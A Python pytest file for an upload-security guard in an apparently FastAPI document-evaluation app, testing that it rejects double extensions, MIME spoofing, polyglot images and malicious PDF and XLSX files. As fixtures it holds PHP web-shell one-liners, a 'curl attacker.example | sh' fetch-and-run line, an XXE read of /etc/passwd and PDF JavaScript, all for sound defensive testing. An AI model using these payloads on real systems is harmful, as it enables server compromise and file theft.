"""Pruebas de mitigación contra inyección de shell, PHP, MIME spoofing y archivos polyglot."""

from __future__ import annotations

import io
import zipfile
from pathlib import Path

import openpyxl
import pytest
from fastapi.testclient import TestClient
from PIL import Image, PngImagePlugin

from app.main import create_app
from app.security.upload_guard import UploadSecurityError, validate_uploaded_file
from app.security.vault import VaultService

ROOT_DIR = Path(__file__).resolve().parent.parent
PROPUESTAS_DIR = ROOT_DIR / "propuestas"


def _make_clean_png() -> bytes:
    buf = io.BytesIO()
    Image.new("RGB", (32, 32), color=(255, 255, 255)).save(buf, format="PNG")
    return buf.getvalue()


def _make_clean_jpg() -> bytes:
    buf = io.BytesIO()
    Image.new("RGB", (32, 32), color=(255, 255, 255)).save(buf, format="JPEG")
    return buf.getvalue()


def _make_clean_xlsx() -> bytes:
    wb = openpyxl.Workbook()
    ws = wb.active
    ws["A1"] = "Cotización"
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def test_real_test_batch_files_pass_upload_guard() -> None:
    tdr = ROOT_DIR / "proyecto.pdf"
    validate_uploaded_file(
        tdr.read_bytes(), tdr.name, content_type="application/pdf", require_pdf=True
    )
    for p in sorted(PROPUESTAS_DIR.iterdir()):
        if p.is_file():
            validate_uploaded_file(p.read_bytes(), p.name)


@pytest.mark.parametrize(
    "filename,payload,mime",
    [
        ("shell.php.jpg", _make_clean_jpg(), "image/jpeg"),
        ("webshell.phtml.png", _make_clean_png(), "image/png"),
        ("exploit.sh.pdf", b"%PDF-1.4\n", "application/pdf"),
        ("trojan.exe.xlsx", _make_clean_xlsx(), "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"),
        ("cmd.jpg", b"<?php system($_GET['cmd']); ?>", "image/jpeg"),
        ("cmd.png", b"#!/bin/bash\nwhoami\n", "image/png"),
        ("fake.pdf", b"\x7fELF\x02\x01\x01\x00", "application/pdf"),
        ("fake.xlsx", b"MZ\x90\x00\x03\x00", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"),
        ("spoofed.jpg", _make_clean_jpg(), "application/x-php"),
        ("spoofed.png", _make_clean_png(), "text/x-shellscript"),
        ("html_xss.pdf", b"<!DOCTYPE html><html><script>alert(1)</script></html>", "text/html"),
    ],
)
def test_rejects_php_shell_executables_double_extensions_and_mime_spoofing(
    filename: str, payload: bytes, mime: str
) -> None:
    with pytest.raises(UploadSecurityError):
        validate_uploaded_file(payload, filename, content_type=mime)


def test_rejects_polyglot_png_and_jpeg_trailing_php_and_obfuscated_metadata() -> None:
    png_polyglot = _make_clean_png() + b"<?php eval(base64_decode('c3lzdGVtKCRfR0VUWzBdKTs=')); ?>"
    with pytest.raises(UploadSecurityError):
        validate_uploaded_file(png_polyglot, "polyglot.png", content_type="image/png")

    jpg_polyglot = _make_clean_jpg() + b"#!/bin/sh\ncurl http://attacker.example/sh | sh\n"
    with pytest.raises(UploadSecurityError):
        validate_uploaded_file(jpg_polyglot, "polyglot.jpg", content_type="image/jpeg")

    # Ofuscación por comentarios PHP y URL-encoding dentro de metadata PNG
    img = Image.new("RGB", (32, 32), color=(255, 255, 255))
    meta = PngImagePlugin.PngInfo()
    meta.add_text("Comment", "<?/*obf*/php $x=$_POST['k']; shell_exec($x); ?>")
    buf = io.BytesIO()
    img.save(buf, format="PNG", pnginfo=meta)
    with pytest.raises(UploadSecurityError):
        validate_uploaded_file(buf.getvalue(), "obf_meta.png", content_type="image/png")


def test_rejects_malicious_pdf_javascript_and_xlsx_macros_or_xxe() -> None:
    malicious_pdf = (
        b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n"
    )
    with pytest.raises(UploadSecurityError):
        validate_uploaded_file(malicious_pdf, "js_exploit.pdf", content_type="application/pdf")

    # XLSX con vbaProject.bin (macro)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr("xl/workbook.xml", "<workbook/>")
        zf.writestr("xl/vbaProject.bin", b"MZ-macro-binary")
    with pytest.raises(UploadSecurityError):
        validate_uploaded_file(buf.getvalue(), "macro.xlsx")

    # XLSX con XXE
    buf_xxe = io.BytesIO()
    with zipfile.ZipFile(buf_xxe, "w") as zf:
        zf.writestr("[Content_Types].xml", '<!DOCTYPE x [<!ENTITY a SYSTEM "file:///etc/passwd">]><Types/>')
        zf.writestr("xl/workbook.xml", "<workbook/>")
    with pytest.raises(UploadSecurityError):
        validate_uploaded_file(buf_xxe.getvalue(), "xxe.xlsx")


def test_api_blocks_disguised_php_upload_and_records_audit_event(tmp_path: Path) -> None:
    vault = VaultService(
        master_key=VaultService.generate_master_key_hex(),
        storage_dir=tmp_path / "vault",
    )
    app = create_app(vault=vault, db_path=tmp_path / "app.db")
    client = TestClient(app)

    login = client.post(
        "/api/v1/auth/login",
        json={"username": "evaluador", "password": "Evaluador2026!"},
    )
    assert login.status_code == 200
    headers = {"Authorization": f"Bearer {login.json()['access_token']}"}

    # Intentar subir shell PHP disfrazada de imagen JPG en /evaluations/run
    res = client.post(
        "/api/v1/evaluations/run",
        headers=headers,
        data={"project_name": "Test Upload Guard"},
        files=[
            (
                "proposals",
                (
                    "oferta.jpg",
                    _make_clean_jpg() + b"<?php echo shell_exec($_GET['c']); ?>",
                    "image/jpeg",
                ),
            )
        ],
    )
    assert res.status_code == 400
    assert "seguridad" in res.json()["detail"].lower() or "polyglot" in res.json()["detail"].lower()

    # Verificar que se registró en bitácora SHA-256 íntegra
    logs = client.get("/api/v1/audit-logs", headers=headers).json()
    assert logs["chain_valid"] is True
    assert any(e["action"] == "security.upload_blocked" for e in logs["entries"])
